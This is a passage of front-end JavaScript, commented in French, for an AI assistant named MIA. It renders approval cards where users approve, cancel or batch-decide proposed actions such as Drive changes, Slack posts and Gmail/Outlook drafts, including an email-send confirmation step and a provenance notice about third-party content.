        const res = await fetchWithSessionGuard(`/settings/schedules/${encodeURIComponent(String(taskId))}/run`, {
            method: 'POST',
            headers: { 'X-CSRF-Token': csrfToken, 'Accept': 'application/json', 'X-Requested-With': 'XMLHttpRequest' },
        });
        const data = await res.json().catch(() => ({}));
        if (data && data.ok && data.url) {
            window.location.href = String(data.url);
            return;
        }
        if (btn) btn.disabled = false;
        showToast(String((data && data.error) || t('Réseau indisponible — réessayez.')), 'error');
    } catch (err) {
        if (btn) btn.disabled = false;
        if (err instanceof Error && err.message === 'SESSION_EXPIRED') return;
        showToast(t('Réseau indisponible — réessayez.'), 'error');
    }
}

/**
 * Carte d'approbation redessinée sur place avec un aperçu à jour (pièce d'un
 * workflow mise à jour depuis la discussion, cf. WorkflowChat côté serveur).
 * Rien si la carte est déjà tranchée ou si une décision est en route.
 */
function refreshDriveCard(id, preview) {
    const old = document.querySelector(`.drive-confirm-card[data-action-id="${Number(id)}"]`);
    if (!old || !old.parentElement || old.classList.contains('is-done') || old.classList.contains('is-superseded')) return;
    // Une décision est en route (bouton désactivé) : sa réponse fera foi.
    if (old.querySelector('.drive-confirm-actions button:disabled')) return;
    const fresh = renderDriveConfirmCard(document.createElement('div'), Object.assign({}, preview || {}, { id: Number(id) }));
    if (!fresh) return;
    if (old.querySelector('.drive-confirm-apercu')?.open) {
        fresh.querySelector('.drive-confirm-apercu')?.setAttribute('open', '');
    }
    old.replaceWith(fresh);
    syncDriveBatchBar();
}

/**
 * Carte remplacée par une proposition révisée (« mets-le en bleu ») : elle
 * reste lisible, grisée, sans boutons — le serveur l'a close, la nouvelle
 * carte est juste en dessous.
 */
function markDriveCardSuperseded(id) {
    const card = document.querySelector(`.drive-confirm-card[data-action-id="${Number(id)}"]`);
    if (!card || card.classList.contains('is-done')) return;
    card.classList.add('is-superseded');
    // Un email remplacé par sa nouvelle version : plus rien à y retoucher.
    if (card.classList.contains('mail-draft-card')) {
        lockMailDraftEditor(card);
        card.querySelector('.mail-draft-panel')?.remove();
    }
    card.querySelectorAll('.drive-confirm-actions').forEach(el => el.remove());
    card.querySelector('.voice-cmd-hint')?.remove();
    const statusEl = card.querySelector('.drive-confirm-status');
    if (statusEl) {
        statusEl.hidden = false;
        statusEl.textContent = t('Remplacée par la nouvelle proposition ci-dessous.');
    }
}

/**
 * Provenance d'une carte (Provenance, côté serveur) : les contenus écrits par
 * des tiers que MIA avait lus avant de proposer l'action, et le rappel de
 * vérifier qu'elle correspond bien à la demande — c'est là qu'on approuve
 * que la vigilance sert. Rien quand l'action ne doit rien à un contenu tiers.
 */
function provenanceHtml(data) {
    const sources = Array.isArray(data && data.provenance) ? data.provenance.filter(Boolean) : [];
    if (!sources.length) return '';
    const items = sources.map(s => `<li>${escHtml(String(s))}</li>`).join('');
    return `<div class="drive-confirm-provenance">`
        + `<div class="drive-confirm-provenance-title">${escHtml(t('Préparé après la lecture de :'))}</div>`
        + `<ul>${items}</ul>`
        + `<div class="drive-confirm-provenance-note">${escHtml(t('Ces contenus sont écrits par des tiers : vérifiez que l’action correspond bien à votre demande.'))}</div>`
        + `</div>`;
}

/**
 * Repère « à la voix » d'une carte : ce que l'on peut DIRE à la place d'un
 * clic. Rendu dans toutes les cartes, affiché seulement pendant une
 * conversation vocale (classe `voice-chat-on` du <body>, cf. main.css) — hors
 * de ce mode, personne n'écoute.
 */
const VOICE_HINT_ICON = '<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M12 2a3 3 0 0 0-3 3v7a3 3 0 0 0 6 0V5a3 3 0 0 0-3-3Z"/><path d="M19 10v2a7 7 0 0 1-14 0v-2"/><line x1="12" y1="19" x2="12" y2="22"/></svg>';
function voiceHintHtml(text) {
    return `<div class="voice-cmd-hint">${VOICE_HINT_ICON}<span>${escHtml(String(text))}</span></div>`;
}

/**
 * Envoie la décision (approve|cancel|send) au serveur et met la carte à jour.
 * `send` n'existe que sur la carte mail : l'email part réellement.
 *
 * Rend l'issue — 'executed' | 'started' (exécuté, suivi asynchrone lancé) |
 * 'cancelled' | 'retry' (rien n'a eu lieu, l'action attend toujours) |
 * 'failed' — pour qui n'a pas la carte sous les yeux : la conversation vocale
 * la dit à voix haute.
 */
async function resolveDriveAction(card, decision) {
    const isSlack = card.classList.contains('slack-draft-card');
    // Carte Slack : le texte modifié est enregistré AVANT de publier — par le
    // clic comme par la voix. Refusé (vide, réseau) : rien ne part.
    if (isSlack && decision !== 'cancel' && !(await flushSlackDraftEdits(card))) return 'refused';
    card.querySelectorAll('.drive-confirm-btn').forEach(b => { b.disabled = true; });
    // Carte mail : plus aucune modification pendant l'exécution — ce qui part
    // est la version enregistrée (flushMailDraftEdits est passé avant).
    if (card.classList.contains('mail-draft-card')) lockMailDraftEditor(card);
    if (isSlack) lockSlackDraftEditor(card);
    const statusEl = card.querySelector('.drive-confirm-status');
    statusEl.hidden = false;
    statusEl.textContent = decision === 'approve' ? (isSlack ? t('Publication en cours…') : t('Exécution en cours…'))
        : (decision === 'send' ? t('Envoi en cours…') : 'Annulation…');

    const fd = new FormData();
    fd.append('action_id', card.dataset.actionId || '');
    fd.append('decision', decision);
    // Sources du menu « + » : si l'accord fait reprendre la réponse (carte
    // d'un connecteur MCP), la reprise part avec les mêmes que le message.
    appendTurnOptions(fd);
    // Conversation de la carte, fixée AVANT l'appel : le service peut mettre
    // plusieurs secondes à répondre, et la personne changer de conversation.
    const cid = String(convId() || '');
    let data;
    try {
        const res = await fetchWithSessionGuard(`/chat/${cid}/drive-action`, {
            method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd,
        });
        data = await res.json();
    } catch (e) {
        data = { error: t('Réseau indisponible — réessayez.') , retryable: true };
    }
    const issue = applyDriveDecision(card, decision, data, cid);
    syncDriveBatchBar();
    syncContinueButton();
    return issue;
}

/**
 * Applique à une carte la réponse d'une décision (carte seule OU lot, cf.
 * resolveDriveBatch) et affiche aussitôt le message d'issue persisté par le
 * serveur (✅, 🚫, ⚠️) : sans lui, ce message n'apparaissait qu'au
 * rechargement, où la carte, elle, a disparu.
 */
/**
 * Plan d'une réponse mis à jour par le serveur après la décision sur sa
 * dernière carte (étapes « en attente » closes) : la carte du plan se
 * redessine, la raison de poursuivre suit (bouton « Continuer »).
 */
function applyPlanUpdate(upd) {
    if (!upd || !upd.message_id || !upd.plan || !Array.isArray(upd.plan.etapes)) return;
    const msg = document.querySelector(`#chatMessages .message[data-message-id="${Number(upd.message_id)}"]`);
    const body = msg?.querySelector('.msg-body');
    if (!msg || !body) return;
    renderPlanCard(body, upd.plan, false);
    if (upd.suite === 'plan' || upd.suite === 'budget') msg.setAttribute('data-suite', upd.suite);
    else msg.removeAttribute('data-suite');
}

function applyDriveDecision(card, decision, data, cid) {
    // Une carte tranchée peut relancer un workflow : son volet se relit.
    try { window.dispatchEvent(new CustomEvent('mia:card-decided', { detail: { id: card.dataset.actionId || '' } })); } catch (_e) { /* best-effort */ }
    if (data && data.plan_update) applyPlanUpdate(data.plan_update);
    const statusEl = card.querySelector('.drive-confirm-status');
    if (statusEl) statusEl.hidden = false;
    const actionsEl = card.querySelector('.drive-confirm-actions');
    if (data && data.ok && data.statut === 'executed') {
        const r = data.resultat || {};
        card.classList.add('is-done');
        if (decision === 'send') card.classList.add('is-sent');
        actionsEl?.remove();
        card.querySelector('.voice-cmd-hint')?.remove();
        // Carte mail : le panneau d'amélioration n'a plus d'objet une fois le
        // brouillon créé ; l'aperçu du message, lui, reste (c'est ce qui a été créé).
        card.querySelector('.mail-draft-panel')?.remove();
        // Toutes les actions ne produisent pas un lien (une exécution de
        // workflow n8n n'a pas d'URL) : sans ce garde, le nom devenait un lien
        // mort vers « # ».
        const nomHtml = r.url
            ? `<a href="${escAttr(String(r.url))}" target="_blank" rel="noopener">« ${escHtml(String(r.nom || ''))} »</a>`
            : `« ${escHtml(String(r.nom || ''))} »`;
        statusEl.innerHTML = `✅ ${escHtml(String(r.type || ''))} ${escHtml(String(r.verbe || ''))} : `
            + nomHtml + escHtml(String(r.extra || ''));
        // Assistant créé : on peut lui parler aussitôt (la liste des
        // assistants de la zone de saisie ne le connaîtra qu'au rechargement).
        if (r.assistant_id) {
            const startBtn = document.createElement('button');
            startBtn.type = 'button';
            startBtn.className = 'drive-confirm-start';
            startBtn.textContent = t('Discuter avec lui');
            startBtn.addEventListener('click', () => startConversationWithAssistant(r.assistant_id, startBtn));
            statusEl.appendChild(startBtn);
        }
        // Workflow créé : l'éditeur, pour le relire, l'ajuster, le publier —
        // ouvert d'office après un clic sur cette carte (openCreatedWorkflow).
        if (r.workflow_id) {
            const editUrl = '/workflows/' + encodeURIComponent(String(r.workflow_id)) + '/edit';
            const openUrl = typeof r.open === 'string' && r.open.indexOf(editUrl) === 0 ? r.open : '';
            const editLink = document.createElement('a');
            editLink.className = 'drive-confirm-start';
            editLink.href = openUrl || editUrl;
            editLink.textContent = t('Ouvrir dans l’éditeur');
            statusEl.appendChild(editLink);
            if (openUrl) card.dataset.workflowOpen = openUrl;
        }
        // Tâche programmée : une première exécution tout de suite, sans
        // attendre son créneau (comme « Exécuter maintenant » de la liste).
        if (r.task_id) {
            const runBtn = document.createElement('button');
            runBtn.type = 'button';
            runBtn.className = 'drive-confirm-start';
            runBtn.textContent = t('Exécuter maintenant');
            runBtn.addEventListener('click', () => runScheduledTaskNow(r.task_id, runBtn));
            statusEl.appendChild(runBtn);
        }
        showDriveOutcome(data);
        // Carte d'un connecteur MCP : MIA reprend la réponse avec le résultat
        // entier du service (le message ✅ ne le montre que replié).
        if (data.suite_job) startActionSuite(data.suite_job, cid);
        // Lancement d'un suivi asynchrone (génération Gamma, dépôt au cerveau
        // MyBrain) : on s'attache au job pour afficher le résultat en direct —
        // sans ça, le lien final n'apparaîtrait qu'au rechargement de la page.
        // Le type vient de la réponse : le serveur sait quel suivi il a lancé.
        if (data.job_id) {
            attachJob(String(data.job_id), { type: String(data.job_type || 'gamma'), convId: String(convId()) });
            return 'started';
        }
        return 'executed';
    } else if (data && data.ok && data.statut === 'cancelled') {
        card.classList.add('is-cancelled');
        actionsEl?.remove();
        card.querySelector('.voice-cmd-hint')?.remove();
        card.querySelector('.mail-draft-panel')?.remove();
        statusEl.textContent = t('🚫 Action annulée — rien n\'a été modifié.');
        showDriveOutcome(data);
        // Dernière carte MCP de la réponse refusée : les autres, approuvées,
        // font reprendre la réponse.
        if (data.suite_job) startActionSuite(data.suite_job, cid);
        return 'cancelled';
    } else {
        const msg = String((data && data.error) || t('Erreur inattendue.'));
        if (data && data.retryable) {
            // Panne réseau, ou envoi refusé AVANT toute exécution (droit
            // d'envoi absent) : l'action est toujours en attente côté serveur.
            // La carte mail se repeint en relecture avec la raison — l'étape
            // de confirmation n'a plus d'objet, le brouillon reste possible.
            if (card.classList.contains('mail-draft-card')) {
                paintMailDraftCard(card, 'preview', { error: msg });
                return 'retry';
            }
            if (card.classList.contains('slack-draft-card')) {
                paintSlackDraftCard(card, 'preview', { error: msg });
                return 'retry';
            }
            card.querySelectorAll('.drive-confirm-btn').forEach(b => { b.disabled = false; });
            statusEl.textContent = '⚠ ' + msg;
            return 'retry';
        }
        card.classList.add('is-failed');
        actionsEl?.remove();
        card.querySelector('.voice-cmd-hint')?.remove();
        statusEl.textContent = '⚠ ' + msg;
        showDriveOutcome(data);
        if (data && data.suite_job) startActionSuite(data.suite_job, cid);
        return 'failed';
    }
}

/**
 * Relevé « Ce que la tâche a fait sans validation » (tâche programmée qui
 * agit seule) : UN message, créé à la première action du tour puis réécrit,
 * placé AVANT la réponse en cours — en base, il est écrit avant elle, et le
 * rechargement le montrera là. Le contenu vient du serveur (Markdown), rendu
 * comme toute réponse.
 */
function upsertAutoRecord(streamEl, rec) {
    if (!rec || !rec.id || typeof rec.content !== 'string') return;
    const existing = document.querySelector(`#chatMessages .message[data-message-id="${Number(rec.id)}"]`);
    if (existing) {
        const content = existing.querySelector('.msg-content');
        const md = content?.querySelector('.md-render');
        if (content && md) {
            content.dataset.raw = rec.content;
            md.innerHTML = renderAssistantMarkdown(rec.content, webOfContent(content));
            hydrateGeneratedFiles(md);
        }
        return;
    }
    const content = appendMessage('assistant', rec.content, [], false, { messageId: rec.id });
    const row = content?.closest('.message');
    const anchor = streamEl?.closest('.message');
    if (row && anchor && anchor !== row && anchor.parentNode === row.parentNode) {
        anchor.parentNode.insertBefore(row, anchor);
    }
}

/**
 * Reprise de la réponse après l'accord d'une carte MCP (McpSuite côté
 * serveur) : une nouvelle réponse s'écrit sous le message ✅, comme un tour
 * ordinaire (trace en direct, Stop, reprise au rechargement).
 * - Une réponse s'écrit encore dans cette conversation (le tour qui a posé la
 *   carte) : la reprise attend derrière elle dans la file — l'écran s'y
 *   rattache une fois cette réponse close.
 * - Conversation quittée entre-temps : suivie sans bulle, comme au chargement.
 */
function startActionSuite(jobId, cid, tries = 0) {
    const cidStr = String(cid || convId() || '');
    if (!jobId || !cidStr) return;
    const running = activeStreams.get(cidStr);
    if (running && String(running.jobId || '') === String(jobId)) return;
    if (running && tries < 900) {
        setTimeout(() => startActionSuite(jobId, cidStr, tries + 1), running.done ? 250 : 1000);
        return;
    }
    if (cidStr !== String(visibleConvId)) {
        attachChatJob(String(jobId), cidStr, null);
        return;
    }
    const el = appendMessage('assistant', '', [], true);
    updateStreamPhase(el, 'analyzing');
    attachChatJob(String(jobId), cidStr, el);
    scrollBottom();
}

/** Message d'issue d'une décision, ajouté au fil (une fois). */
function showDriveOutcome(data) {
    const m = data && data.message;
    if (!m || !m.content) return;
    if (m.id && document.querySelector(`#chatMessages .message[data-message-id="${Number(m.id)}"]`)) return;
    const el = appendMessage('assistant', String(m.content), [], false, { messageId: m.id || null, runHtml: m.run_html || '' });
    // Carte de réalisation : ramenée sous les yeux, avec un bref halo.
    if (m.run_html) window.MiaNativeRun?.reveal(el);
    else scrollBottom();
}

/**
 * Cartes qu'un lot peut trancher : en attente, boutons présents, hors email
 * (un email se relit et se valide sur sa propre carte).
 */
function pendingBatchCards() {
    return [...document.querySelectorAll('#chatMessages .drive-confirm-card')].filter(card =>
        !card.classList.contains('mail-draft-card')
        && !card.classList.contains('is-done')
        && !card.classList.contains('is-cancelled')
        && !card.classList.contains('is-failed')
        && card.querySelector('.drive-confirm-actions')
        && card.dataset.actionId);
}

/**
 * Carte récapitulative « Tout approuver / Tout refuser » : dès que deux
 * cartes au moins attendent, posée sous la dernière. Recalculée à chaque
 * carte rendue ou tranchée.
 */
function syncDriveBatchBar() {
    document.querySelectorAll('#chatMessages .drive-batch-row').forEach(el => el.remove());
    const cards = pendingBatchCards();
    if (cards.length < 2) return;
    const anchor = cards[cards.length - 1].closest('.message');
    if (!anchor) return;
    // Même coque qu'une réponse (avatar réservé, corps) : alignée sur le fil
    // quelle que soit la largeur, mobile compris.
    const row = document.createElement('div');
    row.className = 'message message-assistant drive-batch-row';
    row.innerHTML = '<div class="msg-avatar assistant-avatar drive-batch-spacer" aria-hidden="true"></div><div class="msg-body"></div>';
    const bar = document.createElement('div');
    bar.className = 'drive-batch-bar';
    bar.innerHTML = `
        <div class="drive-batch-text">${escHtml(t('{n} actions attendent votre approbation.', { n: cards.length }))}</div>
        <div class="drive-batch-actions">
            <button type="button" class="drive-confirm-btn drive-confirm-approve" data-batch="approve">${escHtml(t('Tout approuver'))}</button>
            <button type="button" class="drive-confirm-btn drive-confirm-cancel" data-batch="cancel">${escHtml(t('Tout refuser'))}</button>
        </div>
        <div class="drive-batch-status" hidden></div>`;
    bar.querySelectorAll('[data-batch]').forEach(btn => {
        btn.addEventListener('click', () => resolveDriveBatch(btn.dataset.batch, bar));
    });
    row.querySelector('.msg-body').appendChild(bar);
    anchor.insertAdjacentElement('afterend', row);
}

/**
 * Tranche en une fois toutes les cartes du lot : UNE requête, une issue par
 * action (même chemin serveur qu'un clic sur chaque carte).
 */
async function resolveDriveBatch(decision, bar) {
    const cards = pendingBatchCards();
    if (cards.length < 2) { syncDriveBatchBar(); return; }
    if (decision === 'approve' && !window.confirm(t('Approuver les {n} actions en attente ?', { n: cards.length }))) return;
    // Messages Slack retouchés : enregistrés d'abord, puis figés — ce qui part
    // est ce que la carte affiche.
    if (decision === 'approve') {
        for (const card of cards) {
            if (card.classList.contains('slack-draft-card') && !(await flushSlackDraftEdits(card))) return;
        }
    }
    cards.forEach(card => { if (card.classList.contains('slack-draft-card')) lockSlackDraftEditor(card); });
    bar.querySelectorAll('button').forEach(b => { b.disabled = true; });
    const status = bar.querySelector('.drive-batch-status');
    status.hidden = false;
    status.textContent = t('Traitement de {n} actions…', { n: cards.length });
    cards.forEach(card => card.querySelectorAll('.drive-confirm-btn').forEach(b => { b.disabled = true; }));

    const fd = new FormData();
    fd.append('decision', decision);
    cards.forEach(card => fd.append('action_ids[]', card.dataset.actionId));
    appendTurnOptions(fd);
    const cid = String(convId() || '');
    let data;
    try {
        const res = await fetchWithSessionGuard(`/chat/${cid}/drive-actions`, {
            method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd,
        });
        data = await res.json();
    } catch (e) {
        data = null;
    }
    if (!data || !Array.isArray(data.results)) {
        cards.forEach(card => {
            if (card.classList.contains('slack-draft-card')) paintSlackDraftCard(card, 'preview');
            else card.querySelectorAll('.drive-confirm-btn').forEach(b => { b.disabled = false; });
        });
        bar.querySelectorAll('button').forEach(b => { b.disabled = false; });
        status.textContent = '⚠ ' + String((data && data.error) || t('Réseau indisponible — réessayez.'));
        return;
    }
    data.results.forEach(r => {
        const card = cards.find(c => c.dataset.actionId === String(r.id));
        if (!card) return;
        const payload = r.data || {};
        // Email écarté du lot, ou action déjà tranchée ailleurs : la carte
        // reste telle quelle, la raison s'affiche dessous.
        if (payload.skipped || (r.status === 409 && !payload.ok)) {
            card.querySelectorAll('.drive-confirm-btn').forEach(b => { b.disabled = r.status !== 409; });
            const st = card.querySelector('.drive-confirm-status');
            if (st) { st.hidden = false; st.textContent = '⚠ ' + String(payload.error || ''); }
            return;
        }
        applyDriveDecision(card, decision, payload, cid);
    });
    // Cartes MCP approuvées dans le lot : UNE reprise de la réponse pour toutes.
    if (data.suite_job) startActionSuite(data.suite_job, cid);
    syncDriveBatchBar();
    syncContinueButton();
}

// =========================================================
// CARTE DE RELECTURE D'UN EMAIL (brouillon Gmail / Outlook)
// =========================================================
// Variante de la carte d'approbation quand le payload porte un bloc `mail`
// (MailDraftReview::block, côté serveur) : le message tel qu'il partira — À,
// Cc, Objet, corps mis en forme par le MÊME convertisseur que le brouillon —
// et quatre issues : ENVOYER (l'email part réellement, après une confirmation
// dans la carte — mode 'send-confirm'), créer le brouillon, le faire
// améliorer par MIA (préréglages ou consigne libre), l'abandonner.
//
// L'APERÇU EST L'ÉDITEUR : destinataires, copie et objet sont des champs, le
// corps rendu est `contenteditable` — on corrige un mot là où on le lit, sans
// passer par un mode « Modifier ». Le corps édité est reconverti en Markdown
// (`mailHtmlToMarkdown`) : le serveur ne connaît qu'une forme de corps, celle
// que le modèle écrit et que MailHtml convertit, et la part texte du message
// comme la consigne d'amélioration restent lisibles.
//
// Chaque révision est ENREGISTRÉE côté serveur (POST /chat/{id}/mail-draft/
// revise) : « Envoyer » comme « Créer le brouillon » exécutent la dernière
// version ENREGISTRÉE. D'où `flushMailDraftEdits`, appelée AVANT toute issue
// (envoyer, créer, améliorer, version précédente) et quand le focus quitte la
// carte : une modification tapée puis suivie d'un clic sur « Envoyer » part
// d'abord au serveur, et si elle est refusée (adresse invalide, corps vide),
// l'issue n'a PAS lieu — jamais un envoi de l'ancienne version. Cet
// enregistrement ne repeint pas la carte (le curseur resterait perdu, et un
// clic en cours sur un bouton tomberait sur un bouton détruit) : seuls la
// pastille de version et la rangée d'actions sont remplacées.
//
// La carte ne connaît qu'un état enregistré, `card.__preview` (le dernier
// payload rendu par le serveur) ; `card.__history` garde les versions
// précédentes pour « Version précédente » (mémoire de page).
//
// La disponibilité de l'envoi (`mail.envoi`) vient du serveur : le bouton
// n'est jamais masqué, un clic sur un envoi indisponible affiche la raison
// (reconnecter, ou créer le brouillon) — une absence inexpliquée serait
// indistinguable d'un bug. Le serveur re-vérifie le droit au clic.
//
// Le corps HTML vient de MailHtml (tout échappé ou nettoyé par liste blanche,
// seul `href` survit sur les liens) : il est injecté tel quel, les liens
// reçoivent target=_blank pour ne pas quitter la conversation.
const MAIL_DRAFT_ICONS = {
    check:    '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M20 6 9 17l-5-5"/></svg>',
    plane:    '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="m22 2-7 20-4-9-9-4Z"/><path d="M22 2 11 13"/></svg>',
    pencil:   '<svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M12 20h9"/><path d="M16.5 3.5a2.1 2.1 0 0 1 3 3L7 19l-4 1 1-4Z"/></svg>',
    sparkles: '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M12 3l1.9 5.1L19 10l-5.1 1.9L12 17l-1.9-5.1L5 10l5.1-1.9Z"/><path d="M19 17l.8 2.2L22 20l-2.2.8L19 23l-.8-2.2L16 20l2.2-.8Z"/></svg>',
    undo:     '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M9 14 4 9l5-5"/><path d="M4 9h10.5a5.5 5.5 0 0 1 0 11H11"/></svg>',
    close:    '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M18 6 6 18"/><path d="m6 6 12 12"/></svg>',
    mail:     '<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><rect x="3" y="5" width="18" height="14" rx="2"/><path d="m3 7 9 6 9-6"/></svg>',
};

function renderMailDraftCard(target, data) {
    const card = document.createElement('div');
    card.className = 'drive-confirm-card mail-draft-card';
    card.dataset.actionId = String(data.id);
    card.__preview = data;
    card.__history = [];
    card.__bodyDirty = false;
    card.addEventListener('click', onMailDraftCardClick);
    card.addEventListener('keydown', onMailDraftCardKeydown);
    card.addEventListener('input', onMailDraftCardInput);
    card.addEventListener('paste', onMailDraftCardPaste);
    card.addEventListener('focusin', onMailDraftCardFocusin);
    card.addEventListener('focusout', onMailDraftCardFocusout);
    paintMailDraftCard(card, 'preview');
    target.appendChild(card);
    return card;
}

/**
 * Champs courants du brouillon (dernier état ENREGISTRÉ). `tronque` signale
 * un corps raccourci dans l'aperçu : il ne doit alors JAMAIS être renvoyé au
 * serveur, sous peine d'amputer le brouillon réel.
 */
function mailDraftFields(card) {
    const m = (card.__preview && card.__preview.mail) || {};
    return {
        destinataire: String(m.destinataire || ''),
        cc:           String(m.cc || ''),
        objet:        String(m.objet || ''),
        corps:        String(m.corps || ''),
        tronque:      !!m.tronque,
    };
}

/** Le corps affiché : HTML rendu par le serveur, ou texte brut mis en paragraphes. */
function mailDraftBodyHtml(m, fields) {
    if (m.corps_html) return String(m.corps_html);
    return String(fields.corps || '').split(/\n{2,}/)
        .map(par => '<p>' + escHtml(par).replace(/\n/g, '<br>') + '</p>').join('');
}

function mailDraftVersionHtml(m) {
    const version = Number(m.version || 1);
    return version > 1
        ? `<span class="mail-draft-version">${escHtml(t('Version {n}', { n: version }))}${m.revision ? ' · ' + escHtml(String(m.revision)) : ''}</span>`
        : '';
}

/** Rangée d'actions, selon le mode. */
function mailDraftActionsHtml(card, mode, fields) {
    const m = (card.__preview && card.__preview.mail) || {};
    const isReply = !!m.reponse;
    // Envoi possible ? Décidé par le serveur (connexion, droit d'envoi) et
    // porté par l'aperçu ; une carte déposée avant l'arrivée du bouton
    // (payload sans `envoi`) le propose : le serveur tranche au clic.
    const envoi = (m.envoi && typeof m.envoi === 'object') ? m.envoi : { possible: true };
    if (mode === 'send-confirm') {
        // Dernier mot avant l'envoi réel : les destinataires en toutes
        // lettres, le caractère définitif, deux boutons. Jamais de raccourci
        // clavier ici — un Entrée de trop enverrait un email.
        let dest = fields.destinataire || (isReply ? t('l\'expéditeur du message d\'origine') : '');
        if (fields.cc) dest += ' ' + t('(cc : {destinataires})', { destinataires: fields.cc });
        return `
        <div class="drive-confirm-actions mail-draft-actions mail-draft-send-confirm" role="group" aria-label="${escAttr(t('Confirmer l\'envoi'))}">
            <div class="mail-draft-send-question">${MAIL_DRAFT_ICONS.plane}<div>
                <span>${escHtml(t('Envoyer maintenant à {destinataires} ?', { destinataires: dest }))}</span>
                <small>${escHtml(t('Cet envoi est définitif : le message partira immédiatement, sans retour possible.'))}</small>
            </div></div>
            <div class="mail-draft-send-buttons">
                <button type="button" class="drive-confirm-btn mail-draft-btn-send" data-act="send-confirm">${MAIL_DRAFT_ICONS.plane} ${escHtml(t('Confirmer l\'envoi'))}</button>
                <button type="button" class="drive-confirm-btn mail-draft-btn-ghost" data-act="send-cancel">${escHtml(t('Retour'))}</button>
            </div>
        </div>`;
    }
    const approveLabel = isReply ? t('Créer la réponse en brouillon') : t('Créer le brouillon');
    return `
        <div class="drive-confirm-actions mail-draft-actions">
            <button type="button" class="drive-confirm-btn mail-draft-btn-send${envoi.possible ? '' : ' is-unavailable'}" data-act="send"${envoi.possible ? '' : ` title="${escAttr(String(envoi.raison || ''))}"`}>${MAIL_DRAFT_ICONS.plane} ${escHtml(t('Envoyer'))}</button>
            <button type="button" class="drive-confirm-btn mail-draft-btn-soft" data-act="approve">${MAIL_DRAFT_ICONS.check} ${escHtml(approveLabel)}</button>
            <button type="button" class="drive-confirm-btn mail-draft-btn-ghost${mode === 'improve' ? ' is-active' : ''}" data-act="improve">${MAIL_DRAFT_ICONS.sparkles} ${escHtml(t('Améliorer'))}</button>
            ${card.__history.length ? `<button type="button" class="drive-confirm-btn mail-draft-btn-ghost" data-act="undo">${MAIL_DRAFT_ICONS.undo} ${escHtml(t('Version précédente'))}</button>` : ''}
            <button type="button" class="drive-confirm-btn drive-confirm-cancel mail-draft-discard" data-act="cancel">${escHtml(t('Abandonner'))}</button>
        </div>`;
}

/**
 * Repeint toute la carte depuis card.__preview (les modifications non
 * enregistrées sont PERDUES : les appelants passent d'abord par
 * flushMailDraftEdits).
 * mode : 'preview' (relecture, champs et corps éditables en place) |
 *        'improve' (panneau de consignes ouvert sous l'aperçu) |
 *        'send-confirm' (confirmation avant l'envoi réel : lecture seule).
 * opts : {error} message à afficher, {link} {href,label} sous l'erreur,
 *        {busy} libellé d'attente (lecture seule).
 */
function paintMailDraftCard(card, mode = 'preview', opts = {}) {
    const p = card.__preview || {};
    const m = p.mail || {};
    const isReply = !!m.reponse;
    const fields  = mailDraftFields(card);
    const icon    = escAttr(String(p.icone || '/assets/img/gmail.svg'));
    const editable = mode !== 'send-confirm' && !opts.busy;

    // --- En-tête ---------------------------------------------------------
    let html = `
        <div class="mail-draft-head">
            <img src="${icon}" alt="" width="20" height="20">
            <div class="mail-draft-head-text">
                <div class="drive-confirm-title">${escHtml(String(p.action || 'Email'))}</div>
                <div class="drive-confirm-sub">${escHtml(t('Relisez le message : rien ne sera envoyé ni créé sans votre accord.'))}</div>
            </div>
            ${mailDraftVersionHtml(m)}
        </div>`;

    // --- Enveloppe : méta + corps, éditables en place ---------------------
    const autoTo      = isReply ? t('Expéditeur du message d\'origine (automatique)') : '';
    const autoSubject = isReply ? t('Objet repris du message d\'origine') : t('(sans objet)');
    const ro = editable ? '' : ' readonly';
    // L'objet d'une réponse est repris de l'origine par les services : un
    // champ modifiable mentirait.
    const subjectAttrs = isReply
        ? `value="" disabled placeholder="${escAttr(autoSubject)}"`
        : `value="${escAttr(fields.objet)}" placeholder="${escAttr(autoSubject)}"${ro}`;
    const bodyEditable = editable && !m.tronque;
    html += `
        <div class="mail-draft-envelope${editable ? ' is-editable' : ''}">
            <div class="mail-draft-meta">
                <label class="mail-draft-row"><span class="mail-draft-key">${escHtml(t('À'))}</span>
                    <input class="mail-draft-input" name="destinataire" autocomplete="off" spellcheck="false"
                        value="${escAttr(fields.destinataire)}" placeholder="${escAttr(autoTo || t('Adresses séparées par des virgules'))}"${ro}></label>
                ${editable || fields.cc ? `<label class="mail-draft-row"><span class="mail-draft-key">${escHtml(t('Cc'))}</span>
                    <input class="mail-draft-input" name="cc" autocomplete="off" spellcheck="false"
                        value="${escAttr(fields.cc)}" placeholder="${escAttr(t('Ajouter des destinataires en copie'))}"${ro}></label>` : ''}
                <label class="mail-draft-row"><span class="mail-draft-key">${escHtml(t('Objet'))}</span>
                    <input class="mail-draft-input mail-draft-subject" name="objet" autocomplete="off" ${subjectAttrs}></label>
            </div>
            <div class="mail-draft-body${bodyEditable ? ' mail-draft-editable' : ''}"${bodyEditable
                ? ` contenteditable="true" role="textbox" aria-multiline="true" spellcheck="true" aria-label="${escAttr(t('Corps du message'))}"`
                : ''}>${mailDraftBodyHtml(m, fields)}</div>
            ${m.tronque
                ? `<div class="mail-draft-hint">${escHtml(t('Seul l\'aperçu est raccourci : le brouillon complet sera créé.'))}</div>`
